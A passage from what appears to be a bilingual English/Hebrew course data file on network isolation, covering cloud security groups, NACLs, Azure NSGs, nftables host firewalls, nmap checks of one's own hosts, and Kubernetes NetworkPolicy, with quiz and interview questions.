<p>לכן תשתמש ב-groups שהם stateful בתור <strong>ה-policy האמיתי</strong>, וב-NACLs רק בתור מעקה גס שכמעט לא משתנה (למשל "ה-subnet של ה-data אף פעם לא מדבר עם ה-subnet הציבורי"). Policy מפורט ב-NACLs נגמר ברשימה ממוספרת שאף אחד לא מעז לגעת בה. ול-groups שהם stateful יש עוד יתרון, שאין ל-NACLs בכלל.</p>`
        )
      },
      {
        h: T("Security groups that follow the workload", "Security groups שעוקבים אחרי ה-workload"),
        body: T(
          `<p>The best security group rule has no IP address in it. Instead it references the <strong>source security group</strong>: "allow 5432 from anything that wears sg-app". Instances come and go, autoscaling changes IPs, and the rule stays correct. In this Terraform, find the two lines that say who may talk to whom:</p>
<pre>resource "aws_security_group" "db" {
  name   = "orders-db"
  vpc_id = var.vpc_id
  # no ingress blocks here: rules below, so nothing is open by accident
}
resource "aws_vpc_security_group_ingress_rule" "db_from_app" {
  security_group_id            = aws_security_group.db.id
  referenced_security_group_id = aws_security_group.app.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}
resource "aws_vpc_security_group_egress_rule" "app_to_db" {
  security_group_id            = aws_security_group.app.id
  referenced_security_group_id = aws_security_group.db.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}</pre>
<p>Both rules use <code>referenced_security_group_id</code>, one from each side: the DB accepts from the app, and the app may send to the DB. There isn't a single address in the file.</p>
<p>The second rule is there because <strong>egress matters</strong>. A new AWS SG allows all outbound by default. Restricting egress on app SGs (to the DB SG, the proxy, the endpoints) is what stops a compromised app from scanning the VPC.</p>
<p>Also remember that <strong>SGs only allow</strong>; there is no deny rule. Several SGs on one ENI (network interface) add up to a union of allows. If one "temporary" SG with <code>0.0.0.0/0 all</code> is attached next to a perfect one, the temporary one wins.</p>
<p><strong>Azure</strong> works similarly but with priorities. NSG rules have priority 100-4096 (lower first), and after them come default rules at 65000+. One of those is <code>AllowVnetInBound</code>, which allows all traffic inside the VNet. So on Azure you must add your own <code>DenyVnetInBound</code> at e.g. priority 4000 to get real default deny between subnets. Azure's way to "reference a group, not an IP" is <strong>Application Security Groups</strong> (ASGs): <code>source: asg-app, destination: asg-db, port 1433</code>.</p>
<blockquote>⚠️ Production tip: grep your Terraform for <code>0.0.0.0/0</code> on anything that isn't a public load balancer, and for <code>cidr_blocks = [var.vpc_cidr]</code>. "Allow the whole VPC" quietly undoes everything else you built.</blockquote>
<p>A single wrong SG can therefore open the door again. What still stands if that happens?</p>`,
          `<p>חוק ה-security group הכי טוב הוא חוק בלי כתובת IP. במקום כתובת, הוא מפנה ל-<strong>security group של המקור</strong>: "לאפשר 5432 מכל מה שלובש את sg-app". Instances באים והולכים, autoscaling משנה כתובות IP, והחוק נשאר נכון. בקוד Terraform הזה, מצא את שתי השורות שאומרות מי מדבר עם מי:</p>
<pre>resource "aws_security_group" "db" {
  name   = "orders-db"
  vpc_id = var.vpc_id
  # no ingress blocks here: rules below, so nothing is open by accident
}
resource "aws_vpc_security_group_ingress_rule" "db_from_app" {
  security_group_id            = aws_security_group.db.id
  referenced_security_group_id = aws_security_group.app.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}
resource "aws_vpc_security_group_egress_rule" "app_to_db" {
  security_group_id            = aws_security_group.app.id
  referenced_security_group_id = aws_security_group.db.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}</pre>
<p>שני החוקים משתמשים ב-<code>referenced_security_group_id</code>, אחד מכל צד: ה-DB מקבל מהאפליקציה, ולאפליקציה מותר לשלוח ל-DB. אין בקובץ אפילו כתובת אחת.</p>
<p>החוק השני נמצא שם כי <strong>egress חשוב</strong>. SG חדש ב-AWS מרשה כל יציאה כברירת מחדל. הגבלת egress ב-SGs של האפליקציה (ל-SG של ה-DB, ל-proxy, ל-endpoints) היא מה שעוצר אפליקציה פרוצה מלסרוק את ה-VPC.</p>
<p>זכור גם ש-<strong>SGs רק מאפשרים</strong>; אין חוק deny. כמה SGs על אותו ENI (כרטיס רשת וירטואלי) הם איחוד של allows. אם SG "זמני" אחד עם <code>0.0.0.0/0 all</code> מחובר ליד SG מושלם, הזמני מנצח.</p>
<p>ב-<strong>Azure</strong> זה עובד דומה, אבל עם עדיפויות. לחוקי NSG יש priority בין 100 ל-4096 (הנמוך קודם), ואחריהם באים חוקי ברירת מחדל מ-65000 ומעלה. אחד מהם הוא <code>AllowVnetInBound</code>, שמרשה כל תעבורה בתוך ה-VNet. לכן ב-Azure צריך להוסיף <code>DenyVnetInBound</code> משלך, למשל ב-priority 4000, כדי לקבל default deny אמיתי בין subnets. הדרך של Azure "להפנות לקבוצה ולא ל-IP" היא <strong>Application Security Groups</strong> (בקיצור ASGs): <code>source: asg-app, destination: asg-db, port 1433</code>.</p>
<blockquote>⚠️ טיפ לפרודקשן: תעשה grep ב-Terraform על <code>0.0.0.0/0</code> בכל מה שהוא לא load balancer ציבורי, ועל <code>cidr_blocks = [var.vpc_cidr]</code>. "לאפשר את כל ה-VPC" מבטל בשקט את כל השאר שבנית.</blockquote>
<p>כלומר SG שגוי אחד יכול לפתוח את הדלת מחדש. מה עדיין עומד אם זה קורה?</p>`
        )
      },
      {
        h: T("Host firewalls: nftables and iptables as the last wall", "Firewall על המכונה: nftables ו-iptables בתור הקיר האחרון"),
        body: T(
          `<p>A firewall on the machine itself. Cloud firewalls sit outside the VM; a host firewall runs in the machine's own kernel. It's an <strong>independent</strong> wall, with a different owner and a different tool. It works on-prem and on bare metal, where two servers in one subnet talk without crossing the central firewall (step 1), and it can filter traffic between containers on the same host, which no cloud firewall ever sees.</p>
<p>In modern Linux the tool is nftables. Read this file from <code>policy drop</code> downward. Everything after it is an exception:</p>
<pre>#!/usr/sbin/nft -f
flush ruleset
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;     # default deny
    ct state established,related accept                 # stateful replies
    ct state invalid drop
    iif "lo" accept
    ip saddr 10.20.0.0/22  tcp dport 8080 accept         # only from the LB subnet
    ip saddr 10.0.0.0/20   tcp dport 22   accept         # SSH only from shared/bastion
    icmp type echo-request limit rate 5/second accept
    log prefix "nft-drop " counter drop
  }
  chain output {
    type filter hook output priority 0; policy accept;   # tighten in step 7
  }
}</pre>
<p>Two exceptions carry the idea. <code>ct state established,related accept</code> makes the firewall stateful, and each <code>ip saddr</code> line opens one port to one source range. Whatever is left gets logged, counted and dropped.</p>
<p>On older machines you'll meet the same rules in iptables: <code>iptables -P INPUT DROP</code>, <code>iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT</code>, <code>iptables -A INPUT -s 10.20.0.0/22 -p tcp --dport 8080 -j ACCEPT</code>.</p>
<p>You also choose <em>how</em> to say no. <strong>DROP</strong> gives the caller a timeout: it looks like nothing is there, and it slows scanners. <strong>REJECT</strong> sends an RST or ICMP unreachable, so the caller fails fast. Pick DROP at the edges, and REJECT inside if you want faster error messages.</p>
<blockquote>⚠️ Production tip: always load host rules with a safety net when working over SSH, e.g. <code>nft -f rules.nft; sleep 60; nft flush ruleset</code> in a <code>tmux</code>, and cancel the flush once you've confirmed you can still log in. Without it, one Ansible run can lock you out of 300 hosts.</blockquote>
<p>We now have three kinds of L4 rules. It's time to see them stop something.</p>`,
          `<p>Firewall על המכונה עצמה. ה-firewalls של הענן יושבים מחוץ ל-VM; firewall על המכונה רץ ב-kernel שלה. זה קיר <strong>בלתי תלוי</strong>, עם בעלים אחר וכלי אחר. הוא עובד ב-on-prem וב-bare metal, במקום שבו שני שרתים באותו subnet מדברים בלי לעבור ב-firewall המרכזי (שלב 1), והוא יכול לסנן תעבורה בין קונטיינרים על אותה מכונה, שאף firewall של הענן לא רואה.</p>
<p>ב-Linux מודרני הכלי הוא nftables. קרא את הקובץ הזה החל מ-<code>policy drop</code> ומטה. כל מה שבא אחריו הוא חריג:</p>
<pre>#!/usr/sbin/nft -f
flush ruleset
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;     # default deny
    ct state established,related accept                 # stateful replies
    ct state invalid drop
    iif "lo" accept
    ip saddr 10.20.0.0/22  tcp dport 8080 accept         # only from the LB subnet
    ip saddr 10.0.0.0/20   tcp dport 22   accept         # SSH only from shared/bastion
    icmp type echo-request limit rate 5/second accept
    log prefix "nft-drop " counter drop
  }
  chain output {
    type filter hook output priority 0; policy accept;   # tighten in step 7
  }
}</pre>
<p>שני חריגים מחזיקים את הרעיון. השורה <code>ct state established,related accept</code> הופכת את ה-firewall ל-stateful, וכל שורת <code>ip saddr</code> פותחת port אחד לטווח מקור אחד. כל מה שנשאר נרשם ללוג, נספר ונזרק.</p>
<p>על מכונות ישנות יותר תפגוש את אותם חוקים ב-iptables: <code>iptables -P INPUT DROP</code>, ואז <code>iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT</code>, ואז <code>iptables -A INPUT -s 10.20.0.0/22 -p tcp --dport 8080 -j ACCEPT</code>.</p>
<p>אתה גם בוחר <em>איך</em> לומר לא. <strong>DROP</strong> נותן ל-caller timeout: זה נראה כאילו אין שם כלום, וזה מאט סורקים. <strong>REJECT</strong> שולח RST או ICMP unreachable, וה-caller נכשל מהר. בחר DROP בקצוות, ו-REJECT בפנים אם אתה רוצה הודעות שגיאה מהירות.</p>
<blockquote>⚠️ טיפ לפרודקשן: תמיד תטען חוקים על מכונה עם רשת ביטחון כשאתה עובד דרך SSH, למשל <code>nft -f rules.nft; sleep 60; nft flush ruleset</code> בתוך <code>tmux</code>, ותבטל את ה-flush אחרי שווידאת שאתה עדיין יכול להתחבר. בלי זה, הרצה אחת של Ansible יכולה לנעול אותך מחוץ ל-300 מכונות.</blockquote>
<p>עכשיו יש לנו שלושה סוגים של חוקי L4. הגיע הזמן לראות אותם עוצרים משהו.</p>`
        )
      },
      {
        h: T("Prove it: one allowed port, everything else silent", "להוכיח שזה עובד: port אחד מותר, וכל השאר שקט"),
        body: T(
          `<p>For each tier, probe from three places: the allowed source, a wrong source in the same VPC, and outside. The first two probes below run the same command, and only the place changes. The third one, from the allowed source, checks that nothing except 5432 is open:</p>
<pre># from an app-tier host (sg-app)  -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
Connection to 10.20.64.10 5432 port [tcp/postgresql] succeeded!     # MUST SUCCEED

# from a public-subnet host or a CI runner (no sg-app) -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
nc: connect to 10.20.64.10 port 5432 (tcp) timed out                 # MUST FAIL

# port sweep of the DB from the app tier: only 5432 may be open
$ nmap -Pn -p- --min-rate 2000 10.20.64.10
PORT     STATE    SERVICE
5432/tcp open     postgresql
All other 65534 ports: filtered                                       # "filtered" = dropped by SG</pre>
<p>Read nmap's states the same way as in step 0. <code>open</code> means allowed and listening. <code>closed</code> means that packets arrive and nothing listens, so the firewall is <em>not</em> blocking. <code>filtered</code> means no answer: a firewall dropped it.</p>
<p>Then verify the rule itself, not only the effect. On a host, run <code>nft list ruleset</code> and watch the drop counter grow while you probe from the wrong source. In AWS, confirm that the DB SG has no CIDR-based rules at all. The first column should say <code>None</code>:</p>
<pre>$ aws ec2 describe-security-group-rules --filters Name=group-id,Values=sg-0db \\
    --query 'SecurityGroupRules[?!IsEgress].[CidrIpv4,ReferencedGroupInfo.GroupId,FromPort]' --output text
None    sg-0app    5432          # only a reference to sg-app, no CIDR</pre>
<p>Now the timeout from the opening has an explanation: a NACL has no memory, so the reply needed a rule of its own. Remember to write policy in stateful groups that reference other groups, to restrict egress too, and to treat only <code>filtered</code> as blocked. The <strong>firewall simulator</strong> below lets you practice: order rules, fire test packets and watch which rule matches first.</p>
<p>Inside a Kubernetes cluster these rules see mostly nodes, not Pods. That's why the cluster needs a wall of its own, in <a href="#/lesson/iso-4-k8s-networkpolicy">step 4, NetworkPolicy</a>. To understand connection tracking in depth, read <a href="#/lesson/net-nat-conntrack">NAT and conntrack</a>.</p>`,
          `<p>לכל שכבה בודקים משלושה מקומות: מקור מותר, מקור לא נכון באותו VPC, ומבחוץ. שתי הבדיקות הראשונות כאן מריצות את אותה פקודה, ורק המקום משתנה. השלישית, מהמקור המותר, בודקת ששום דבר חוץ מ-5432 לא פתוח:</p>
<pre># from an app-tier host (sg-app)  -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
Connection to 10.20.64.10 5432 port [tcp/postgresql] succeeded!     # MUST SUCCEED

# from a public-subnet host or a CI runner (no sg-app) -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
nc: connect to 10.20.64.10 port 5432 (tcp) timed out                 # MUST FAIL

# port sweep of the DB from the app tier: only 5432 may be open
$ nmap -Pn -p- --min-rate 2000 10.20.64.10
PORT     STATE    SERVICE
5432/tcp open     postgresql
All other 65534 ports: filtered                                       # "filtered" = dropped by SG</pre>
<p>קוראים את המצבים של nmap כמו בשלב 0. המצב <code>open</code> אומר שמותר ומישהו מאזין. המצב <code>closed</code> אומר שה-packets מגיעים ואף אחד לא מאזין, כלומר ה-firewall <em>לא</em> חוסם. המצב <code>filtered</code> אומר שאין תשובה: firewall זרק את זה.</p>
<p>אחר כך בודקים את החוק עצמו, לא רק את התוצאה. על מכונה, הרץ <code>nft list ruleset</code> ותראה איך מונה ה-drop עולה בזמן שאתה בודק מהמקור הלא נכון. ב-AWS, ודא של-SG של ה-DB אין בכלל חוקים מבוססי CIDR. בעמודה הראשונה צריך להופיע <code>None</code>:</p>
<pre>$ aws ec2 describe-security-group-rules --filters Name=group-id,Values=sg-0db \\
    --query 'SecurityGroupRules[?!IsEgress].[CidrIpv4,ReferencedGroupInfo.GroupId,FromPort]' --output text
None    sg-0app    5432          # only a reference to sg-app, no CIDR</pre>
<p>עכשיו יש הסבר ל-timeout שבפתיחה: ל-NACL אין זיכרון, ולכן התשובה הייתה צריכה חוק משלה. זכור לכתוב policy ב-groups שהם stateful ומפנים ל-groups אחרים, להגביל גם egress, ולהתייחס רק ל-<code>filtered</code> כחסום. ב<strong>סימולטור ה-firewall</strong> למטה אפשר לתרגל: מסדרים חוקים, שולחים packets לבדיקה, ורואים איזה חוק תופס ראשון.</p>
<p>בתוך cluster של Kubernetes החוקים האלה רואים בעיקר nodes, לא Pod-ים. לכן ה-cluster צריך קיר משלו, ב<a href="#/lesson/iso-4-k8s-networkpolicy">שלב 4, על NetworkPolicy</a>. כדי להבין לעומק את המעקב אחרי חיבורים, קרא את <a href="#/lesson/net-nat-conntrack">השיעור על NAT ו-conntrack</a>.</p>`
        )
      }
    ],
    diagram: `  client 10.20.17.5:51734  --SYN dport 5432-->  db 10.20.64.10:5432
                           <--SYN/ACK dport 51734--
  SG (stateful):   allow in 5432 from sg-app            reply auto-allowed
  NACL (stateless): in  100 allow 5432 from 10.20.16.0/20
                    out 100 allow 1024-65535 to 10.20.16.0/20   <- forget this = timeouts
  host nftables:   policy drop; ct established accept; saddr LB tcp 8080 accept`,
    handsOn: [
      { cmd: "nmap -Pn -p- --min-rate 2000 <db-ip>", what: T("Sweep all 65,535 TCP ports from an allowed host. Exactly the expected ports should be 'open'; the rest 'filtered'.", "לסרוק את כל 65,535 ה-ports של TCP ממכונה מורשית. בדיוק ה-ports הצפויים צריכים להיות 'open', וכל השאר 'filtered'.") },
      { cmd: "aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values=0.0.0.0/0 --query 'SecurityGroups[].[GroupId,GroupName]' --output table", what: T("Find every SG open to the whole internet. Anything that isn't a public load balancer is a finding.", "למצוא כל SG שפתוח לכל האינטרנט. כל מה שהוא לא load balancer ציבורי הוא ממצא.") },
      { cmd: "sudo nft list ruleset ; sudo nft list chain inet filter input -a", what: T("Show the live host firewall with rule handles and counters. Watch the drop counter while probing from a wrong source.", "להציג את ה-firewall החי על המכונה עם handles ומונים. תסתכל על מונה ה-drop בזמן שאתה בודק ממקור לא נכון.") },
      { cmd: "az network nic list-effective-nsg -g rg-prod -n vm-db-nic", what: T("Azure: show the effective NSG rules on a NIC (subnet NSG and NIC NSG combined, including the default AllowVnetInBound).", "Azure: להציג את חוקי ה-NSG האפקטיביים על NIC (ה-NSG של ה-subnet ושל ה-NIC ביחד, כולל ה-AllowVnetInBound של ברירת המחדל).") }
    ],
    mnemonic: T(
      "\"SGs remember, NACLs don't.\" Reference groups, not IPs. nmap: open = allowed, closed = reachable, filtered = walled.",
      "\"SGs זוכרים, NACLs לא.\" מפנים ל-groups, לא לכתובות IP. ב-nmap: open = מותר, closed = נגיש, filtered = מאחורי קיר."
    ),
    pitfalls: [
      T("Adding an inbound NACL rule but forgetting outbound ephemeral ports: the SYN arrives, the SYN/ACK is dropped, the client sees a timeout.", "להוסיף חוק NACL נכנס ולשכוח את ה-ephemeral ports ביציאה: ה-SYN מגיע, ה-SYN/ACK נזרק, וה-client רואה timeout."),
      T("Leaving the default 'allow all outbound' on app SGs. A compromised app can then scan and reach every port in the VPC.", "להשאיר את ה-'allow all outbound' של ברירת המחדל ב-SGs של האפליקציה. אפליקציה פרוצה יכולה אז לסרוק ולהגיע לכל port ב-VPC."),
      T("On Azure, forgetting the default AllowVnetInBound rule: without an explicit deny at a lower priority number, all subnets in the VNet can talk.", "ב-Azure, לשכוח את חוק ה-AllowVnetInBound של ברירת המחדל: בלי deny מפורש עם מספר priority נמוך יותר, כל ה-subnets ב-VNet יכולים לדבר."),
      T("Attaching an extra 'debug' SG with broad rules. SG rules are a union: the broadest one wins, and it's rarely removed.", "לחבר SG נוסף 'לדיבאג' עם חוקים רחבים. חוקי SG הם איחוד: הרחב ביותר מנצח, ובדרך כלל אף אחד לא מסיר אותו.")
    ],
    interview: [
      {
        q: T("Security group vs NACL: which do you use for what?", "Security group מול NACL: במה משתמשים למה?"),
        a: T("Security groups are stateful, attach to ENIs, allow-only, and can reference other SGs: they're the real per-workload policy. NACLs are stateless, attach to subnets, ordered with allow and deny, and need ephemeral ports for replies: use them as a coarse subnet guardrail or to quickly block a bad CIDR, not for detailed policy.", "Security groups הם stateful, מחוברים ל-ENIs, רק allow, ויכולים להפנות ל-SGs אחרים: הם ה-policy האמיתי לכל workload. NACLs הם stateless, מחוברים ל-subnets, מסודרים עם allow ו-deny, וצריכים ephemeral ports לתשובות: משתמשים בהם כמעקה גס ל-subnet או כדי לחסום מהר CIDR רע, לא בשביל policy מפורט.")
      },
      {
        q: T("nmap shows port 6379 as 'closed' on your Redis host from a web server. Is Redis isolated from the web tier?", "nmap מראה את port 6379 כ-'closed' על מכונת ה-Redis שלך, כשסורקים משרת web. האם Redis מבודד משכבת ה-web?"),
        a: T("No. 'Closed' means the probe reached the host and got an RST: the network path is open, Redis just isn't listening (or a host REJECT). Isolation should show 'filtered' (dropped). Fix the SG so only the app SG can reach 6379.", "לא. 'Closed' אומר שהבדיקה הגיעה למכונה וקיבלה RST: המסלול ברשת פתוח, רק ש-Redis לא מאזין (או REJECT על המכונה). בידוד צריך להראות 'filtered' (נזרק). מתקנים את ה-SG כך שרק ה-SG של האפליקציה יגיע ל-6379.")
      }
    ],
    quiz: [
      {
        q: T("You add NACL inbound rule 'allow tcp 5432 from app subnet' to the DB subnet. Clients now time out. Why?", "הוספת ל-subnet של ה-DB חוק NACL נכנס 'allow tcp 5432 from app subnet'. עכשיו ה-clients מקבלים timeout. למה?"),
        options: [T("Postgres needs UDP too", "Postgres צריך גם UDP"), T("NACLs are stateless: outbound replies to ephemeral ports 1024-65535 aren't allowed", "NACLs הם stateless: התשובות היוצאות ל-ephemeral ports בטווח 1024-65535 לא מותרות"), T("NACL rules take an hour to apply", "לוקח שעה עד שחוקי NACL נכנסים לתוקף"), T("The SG overrides the NACL", "ה-SG דורס את ה-NACL")],
        answer: 1,
        explain: T("Each packet is evaluated alone. The reply leaves the DB subnet toward the client's ephemeral port and needs its own outbound allow.", "כל packet נבדק לבד. התשובה יוצאת מה-subnet של ה-DB לכיוון ה-ephemeral port של ה-client, וצריכה allow יוצא משלה.")
      },
      {
        q: T("Best way to let the app tier reach the DB in AWS?", "מה הדרך הכי טובה לאפשר לשכבת האפליקציה להגיע ל-DB ב-AWS?"),
        options: [T("Allow 5432 from the VPC CIDR", "לאפשר 5432 מה-CIDR של ה-VPC"), T("Allow 5432 from 0.0.0.0/0, the DB has a password", "לאפשר 5432 מ-0.0.0.0/0, יש ל-DB סיסמה"), T("Allow 5432 from the app's security group (SG reference)", "לאפשר 5432 מה-security group של האפליקציה (הפניה ל-SG)"), T("Allow all ports from the app subnet", "לאפשר את כל ה-ports מה-subnet של האפליקציה")],
        answer: 2,
        explain: T("An SG reference follows the workload as instances scale and excludes everything else in the VPC.", "הפניה ל-SG עוקבת אחרי ה-workload כשה-instances גדלים וקטנים, ומשאירה בחוץ את כל השאר ב-VPC.")
      },
      {
        q: T("Azure: you created an NSG with one rule 'allow 1433 from asg-app' on the DB subnet. Can a VM in another subnet of the same VNet reach the DB on 22?", "Azure: יצרת NSG עם חוק אחד 'allow 1433 from asg-app' על ה-subnet של ה-DB. האם VM ב-subnet אחר באותו VNet מגיע ל-DB על port 22?"),
        options: [T("No, NSGs are default deny", "לא, NSGs הם default deny"), T("Yes: the default rule AllowVnetInBound (65000) allows all VNet traffic", "כן: חוק ברירת המחדל AllowVnetInBound (65000) מרשה כל תעבורה בתוך ה-VNet"), T("Only if peering exists", "רק אם יש peering"), T("Only over ICMP", "רק ב-ICMP")],
        answer: 1,
        explain: T("NSG default rules allow VNet-internal traffic. Add an explicit deny for VirtualNetwork at a priority below 65000 to get real isolation.", "חוקי ברירת המחדל של NSG מרשים תעבורה בתוך ה-VNet. מוסיפים deny מפורש ל-VirtualNetwork ב-priority מתחת ל-65000 כדי לקבל בידוד אמיתי.")
      },
      {
        q: T("Which nmap state proves a firewall dropped the probe?", "איזה מצב של nmap מוכיח ש-firewall זרק את הבדיקה?"),
        options: [T("open", "open"), T("closed", "closed"), T("filtered", "filtered"), T("unfiltered", "unfiltered")],
        answer: 2,
        explain: T("Filtered means no response (or an ICMP admin-prohibited), which is what a drop looks like. Closed means an RST came back from the host.", "Filtered אומר שאין תשובה (או ICMP של admin-prohibited), וזה בדיוק איך ש-drop נראה. Closed אומר ש-RST חזר מהמכונה.")
      }
    ],
    playground: "firewall",
    related: ["net-firewalls", "net-nat-conntrack", "iso-2-l3-subnets-routing", "iso-4-k8s-networkpolicy", "pr-network-isolation-deep"]
  });

  // ------------------------------------------------------------------ iso-4: Kubernetes NetworkPolicy
  INFRA.lessons.push({
    id: "iso-4-k8s-networkpolicy",
    track: "networking",
    order: 144,
    icon: "☸️",
    level: 3,
    minutes: 16,
    title: T("Isolation step 4: Kubernetes NetworkPolicy, namespaces and Cilium", "בידוד שלב 4: NetworkPolicy ב-Kubernetes, namespaces ו-Cilium"),
    tldr: T(
      "Inside a cluster every Pod can reach every Pod until a NetworkPolicy selects it. Roll out per namespace: default-deny ingress and egress, allow DNS, allow same-namespace, allow named dependencies. Only the CNI enforces policy (Calico, Cilium, cloud dataplanes), and Cilium adds L7 and FQDN rules plain NetworkPolicy can't express.",
      "בתוך cluster כל Pod מגיע לכל Pod, עד ש-NetworkPolicy בוחרת אותו. פורסים לפי namespace: default deny ל-ingress ול-egress, לאפשר DNS, לאפשר בתוך ה-namespace, לאפשר dependencies מוגדרים בשם. רק ה-CNI אוכף policy (Calico, Cilium, dataplanes של ספקי הענן), ו-Cilium מוסיף חוקי L7 ו-FQDN ש-NetworkPolicy רגילה לא יכולה לבטא."
    ),
    intro: T(
      `<p>The payments team asks for isolation in the cluster, so you write your first NetworkPolicy and apply it to their namespace. Kubernetes answers <code>created</code>. On one cluster, a minute later, every Pod in payments logs <code>could not resolve host</code>. On another cluster you apply the same file and nothing changes at all: a Pod from marketing still opens a connection to the ledger.</p>
<p>Both results are normal, and both have simple explanations. In this step you'll learn the few rules behind NetworkPolicy, get a set of policies that every namespace can start from, and roll them out without breaking production. You'll also learn to check whether your cluster enforces policies in the first place.</p>`,
      `<p>צוות התשלומים מבקש בידוד ב-cluster, אז אתה כותב NetworkPolicy ראשונה ומחיל אותה על ה-namespace שלהם. Kubernetes עונה <code>created</code>. ב-cluster אחד, דקה אחר כך, כל ה-Pod-ים של payments כותבים ללוג <code>could not resolve host</code>. ב-cluster אחר אתה מחיל את אותו קובץ ושום דבר לא משתנה: Pod של marketing עדיין פותח חיבור ל-ledger.</p>
<p>שתי התוצאות רגילות, ולשתיהן יש הסבר פשוט. בשלב הזה תלמד את הכללים המעטים שמאחורי NetworkPolicy, תקבל סט של policies שכל namespace יכול להתחיל ממנו, ותפרוס אותן בלי לשבור את פרודקשן. תלמד גם לבדוק אם ה-cluster שלך בכלל אוכף policies.</p>`
    ),
    analogy: T(
      "A Kubernetes cluster without policies is a coworking space where every room has no door. A NetworkPolicy is a door with a guest list, but the guest list is written by labels ('anyone wearing a payments badge'), not names, because people (Pods) change desks every few minutes. The CNI is the security guard who actually reads the list; if you hired one who can't read (plain Flannel), the lists on the doors do nothing.",
      "Cluster של Kubernetes בלי policies הוא חלל עבודה משותף שבו לאף חדר אין דלת. NetworkPolicy היא דלת עם רשימת אורחים, אבל הרשימה כתובה לפי labels ('כל מי שעונד תג של payments'), לא לפי שמות, כי אנשים (Pod-ים) מחליפים שולחן כל כמה דקות. ה-CNI הוא המאבטח שבאמת קורא את הרשימה; אם שכרת אחד שלא יודע לקרוא (Flannel רגיל), הרשימות על הדלתות לא עושות כלום."
    ),
    sections: [
      {
        h: T("How NetworkPolicy really works", "איך NetworkPolicy באמת עובדת"),
        body: T(
          `<p>Four rules explain almost every NetworkPolicy surprise:</p>
<ol>
<li><strong>Non-isolated by default.</strong> A Pod not selected by any policy accepts and sends everything.</li>
<li><strong>Selection isolates.</strong> As soon as one policy with <code>policyTypes: [Ingress]</code> selects a Pod, that Pod's ingress becomes deny-by-default. The same goes for Egress. A policy can only <em>allow</em>; there is no deny rule in the core API.</li>
<li><strong>Policies are additive.</strong> The allowed set is the union of all policies selecting the Pod. Order doesn't matter, and nothing overrides anything.</li>
<li><strong>Both ends must agree.</strong> For A to reach B, A's egress must allow it <em>and</em> B's ingress must allow it (if both are isolated).</li>
</ol>
<p>The peers are written in <code>from</code> and <code>to</code> with label selectors, and here there is one famous trap: YAML list items are OR, fields in the same item are AND. These two policies differ by a single dash. Find it:</p>
<pre># ONE item: pods labeled app=api IN namespaces labeled team=shop  (AND)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
      podSelector:       { matchLabels: { app: api } }

# TWO items: any pod in team=shop namespaces, OR app=api pods in THIS namespace  (OR)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
    - podSelector:       { matchLabels: { app: api } }</pre>
<p>The first allows only the api Pods of the shop team. The second allows <em>every</em> Pod of the shop team, and also every api Pod in the policy's own namespace, so it's much wider. When you review a policy, count the dashes.</p>
<p>The rules say what should happen, but who makes it happen? Not Kubernetes itself. The API server only stores the object, and the <strong>CNI plugin</strong> enforces it. Calico, Cilium, Antrea, GKE Dataplane V2 (Cilium-based), Azure CNI powered by Cilium, and the AWS VPC CNI (with its network policy agent enabled) do. Plain Flannel does not: the API accepts the object and nothing happens. That is our second cluster.</p>
<p>With the rules clear, which policies should a namespace start with?</p>`,
          `<p>ארבעה כללים מסבירים כמעט כל הפתעה של NetworkPolicy:</p>
<ol>
<li><strong>ברירת המחדל היא לא מבודד.</strong> Pod שאף policy לא בוחרת בו מקבל ושולח הכול.</li>
<li><strong>בחירה מבודדת.</strong> ברגע ש-policy אחת עם <code>policyTypes: [Ingress]</code> בוחרת Pod, ה-ingress של ה-Pod הזה הופך ל-deny כברירת מחדל. אותו דבר נכון ל-Egress. Policy יכולה רק <em>לאפשר</em>; אין חוק deny ב-API הבסיסי.</li>
<li><strong>Policies מצטברות.</strong> מה שמותר הוא האיחוד של כל ה-policies שבוחרות את ה-Pod. הסדר לא משנה, ואף אחת לא דורסת אחרת.</li>
<li><strong>שני הצדדים צריכים להסכים.</strong> כדי ש-A יגיע ל-B, ה-egress של A צריך לאפשר את זה <em>וגם</em> ה-ingress של B (אם שניהם מבודדים).</li>
</ol>
<p>את הצד השני כותבים תחת <code>from</code> או <code>to</code> עם סלקטורים של labels, וכאן יש מלכודת מפורסמת אחת: פריטים ברשימת YAML הם OR, ושדות באותו פריט הם AND. שתי ה-policies האלה נבדלות במקף אחד. נסה למצוא אותו:</p>
<pre># ONE item: pods labeled app=api IN namespaces labeled team=shop  (AND)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
      podSelector:       { matchLabels: { app: api } }

# TWO items: any pod in team=shop namespaces, OR app=api pods in THIS namespace  (OR)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
    - podSelector:       { matchLabels: { app: api } }</pre>
<p>הראשונה מאפשרת רק את ה-Pod-ים של api אצל צוות shop. השנייה מאפשרת <em>כל</em> Pod של צוות shop, וגם כל Pod של api ב-namespace של ה-policy עצמה, ולכן היא הרבה יותר רחבה. כשאתה עושה review ל-policy, ספור מקפים.</p>
<p>הכללים אומרים מה אמור לקרות, אבל מי גורם לזה לקרות? לא Kubernetes עצמו. ה-API server רק שומר את האובייקט, ומי שאוכף הוא ה-<strong>CNI plugin</strong>. אוכפים policy: Calico, Cilium, Antrea, GKE Dataplane V2 (מבוסס Cilium), Azure CNI powered by Cilium, וגם AWS VPC CNI (כשה-network policy agent שלו מופעל). Flannel רגיל לא אוכף: ה-API מקבל את האובייקט ושום דבר לא קורה. זה ה-cluster השני שלנו.</p>
<p>עכשיו, כשהכללים ברורים, עם אילו policies כדאי ש-namespace יתחיל?</p>`
        )
      },
      {
        h: T("The namespace baseline: four policies every namespace ships with", "ה-baseline של namespace: ארבע policies שכל namespace מקבל"),
        body: T(
